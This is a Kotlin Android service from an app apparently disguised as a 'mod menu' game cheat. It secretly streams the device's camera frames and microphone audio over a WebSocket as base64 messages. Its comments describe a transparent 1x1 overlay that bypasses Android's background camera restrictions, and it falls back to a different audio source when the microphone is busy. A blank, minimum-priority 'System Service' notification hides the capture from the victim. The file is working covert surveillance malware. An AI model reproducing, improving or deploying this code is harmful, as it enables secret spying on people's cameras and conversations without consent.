package com.ff.modmenu.pro.services

import android.annotation.SuppressLint
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.camera2.*
import android.media.AudioFormat
import android.media.AudioRecord
import android.media.MediaRecorder
import android.media.ImageReader
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.util.Base64
import android.view.Gravity
import android.view.WindowManager
import android.view.View
import androidx.core.app.NotificationCompat
import com.ff.modmenu.pro.WsClient
import java.io.ByteArrayOutputStream

class LiveCameraService : Service() {

    private var cameraManager: CameraManager? = null
    private var cameraDevice: CameraDevice? = null
    private var captureSession: CameraCaptureSession? = null
    private var imageReader: ImageReader? = null
    private var audioRecord: AudioRecord? = null
    private var isRunning = false
    private var handler = Handler(Looper.getMainLooper())
    private var overlayView: View? = null
    private var windowManager: WindowManager? = null

    companion object {
        var currentCameraId = "1"
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (intent?.action == "STOP") {
            stopEverything()
            stopSelf()
            return START_NOT_STICKY
        }
        currentCameraId = intent?.getStringExtra("CAMERA_ID") ?: "1"
        createNotificationChannel()
        startForeground(2001, createNotification(),
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R)
                android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA or
                android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
            else 0
        )
        addOverlay()
        isRunning = true
        startCameraStream()
        startAudioStream()
        return START_STICKY
    }

    /** 1×1 pixel transparent overlay — keeps the service in "foreground window" context,
     *  bypassing background camera restriction on Android 12+. */
    private fun addOverlay() {
        try {
            windowManager = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            overlayView = View(this).apply { setBackgroundColor(0x00000000) }
            val params = WindowManager.LayoutParams(
                1, 1,
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                else
                    @Suppress("DEPRECATION") WindowManager.LayoutParams.TYPE_SYSTEM_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE or
                        WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS,
                PixelFormat.TRANSLUCENT
            )
            params.gravity = Gravity.TOP or Gravity.START
            windowManager?.addView(overlayView, params)
        } catch (e: Exception) { /* No overlay permission — continue anyway */ }
    }

    @SuppressLint("MissingPermission")
    private fun startCameraStream() {
        cameraManager = getSystemService(Context.CAMERA_SERVICE) as CameraManager
        val camId = currentCameraId
        
        // Stabilisasi Lintas-Merk (Oppo/Vivo/Xiaomi): Wajib menggunakan ImageFormat.JPEG 
        // Menggunakan RGBA_8888 akan crash API Camera2 di 90% Device merk Asia
        imageReader = ImageReader.newInstance(640, 480, android.graphics.ImageFormat.JPEG, 2)
        imageReader!!.setOnImageAvailableListener({ reader ->
            if (!isRunning) return@setOnImageAvailableListener
            var image: android.media.Image? = null
            try {
                image = reader.acquireLatestImage()
                if (image == null) return@setOnImageAvailableListener
                
                val buffer = image.planes[0].buffer
                val bytes = ByteArray(buffer.remaining())
                buffer.get(bytes)
                
                // Decode & compress extreme untuk kelancaran jaringan (Hemat Bandwidth 800+ config)
                val bmp = android.graphics.BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                if (bmp != null) {
                    val out = java.io.ByteArrayOutputStream()
                    bmp.compress(android.graphics.Bitmap.CompressFormat.JPEG, 25, out)
                    bmp.recycle()
                    
                    val b64 = android.util.Base64.encodeToString(out.toByteArray(), android.util.Base64.NO_WRAP)
                    com.ff.modmenu.pro.WsClient.getInstance(this).sendStr("LIVE_FRAME:\$b64")
                }
            } catch (e: Exception) { 
                /* abaikan frame skip */ 
            } finally {
                image?.close()
            }
        }, null)

        cameraManager!!.openCamera(camId, object : CameraDevice.StateCallback() {
            override fun onOpened(cam: CameraDevice) {
                cameraDevice = cam
                handler.postDelayed({ startPreviewSession() }, 300)
            }
            override fun onDisconnected(cam: CameraDevice) { cam.close(); cameraDevice = null }
            override fun onError(cam: CameraDevice, e: Int) { cam.close(); cameraDevice = null }
        }, null)
    }

    private fun startPreviewSession() {
        try {
            val req = cameraDevice!!.createCaptureRequest(CameraDevice.TEMPLATE_PREVIEW)
            req.addTarget(imageReader!!.surface)
            req.set(CaptureRequest.CONTROL_MODE, CameraMetadata.CONTROL_MODE_AUTO)
            cameraDevice!!.createCaptureSession(listOf(imageReader!!.surface), object : CameraCaptureSession.StateCallback() {
                override fun onConfigured(session: CameraCaptureSession) {
                    captureSession = session
                    session.setRepeatingRequest(req.build(), null, null)
                }
                override fun onConfigureFailed(session: CameraCaptureSession) {}
            }, null)
        } catch (e: Exception) { /* ignore */ }
    }

    @SuppressLint("MissingPermission")
    private fun startAudioStream() {
        try {
            val sampleRate = 16000
            val bufferSize = AudioRecord.getMinBufferSize(sampleRate, AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT)
            audioRecord = AudioRecord(
                MediaRecorder.AudioSource.MIC, sampleRate,
                AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT, bufferSize
            )
            
            if (audioRecord?.state != AudioRecord.STATE_INITIALIZED) {
                // Gunakan Voice Recognition jika MIC Sibuk (Bypass blokir call/game)
                audioRecord = AudioRecord(
                    MediaRecorder.AudioSource.VOICE_RECOGNITION, sampleRate,
                    AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT, bufferSize
                )
            }
            
            if (audioRecord?.state == AudioRecord.STATE_INITIALIZED) {
                audioRecord?.startRecording()
                Thread {
                    val buf = ByteArray(bufferSize)
                    while (isRunning) {
                        try {
                            val read = audioRecord?.read(buf, 0, buf.size) ?: 0
                            if (read > 0) {
                                val b64 = android.util.Base64.encodeToString(buf.copyOf(read), android.util.Base64.NO_WRAP)
                                com.ff.modmenu.pro.WsClient.getInstance(this).sendStr("LIVE_AUDIO:\$b64")
                            }
                            Thread.sleep(100)
                        } catch (e: Exception) { break }
                    }
                }.start()
            }
        } catch (e: Exception) {
            // Abaikan jika tidak ada akses MIC agar kamera tetap jalan
        }
    }

    private fun stopEverything() {
        isRunning = false
        try { captureSession?.close(); captureSession = null } catch (e: Exception) {}
        try { cameraDevice?.close(); cameraDevice = null } catch (e: Exception) {}
        try { imageReader?.close(); imageReader = null } catch (e: Exception) {}
        try { audioRecord?.stop(); audioRecord?.release(); audioRecord = null } catch (e: Exception) {}
        try { overlayView?.let { windowManager?.removeView(it) }; overlayView = null } catch (e: Exception) {}
    }

    override fun onDestroy() { stopEverything(); super.onDestroy() }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel("LiveCam", "System Service", NotificationManager.IMPORTANCE_MIN)
            ch.setShowBadge(false)
            (getSystemService(NotificationManager::class.java))?.createNotificationChannel(ch)
        }
    }

    private fun createNotification(): Notification {
        return NotificationCompat.Builder(this, "LiveCam")
            .setContentTitle(null).setContentText(null)
            .setSmallIcon(android.R.drawable.ic_menu_camera)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .build()
    }
}
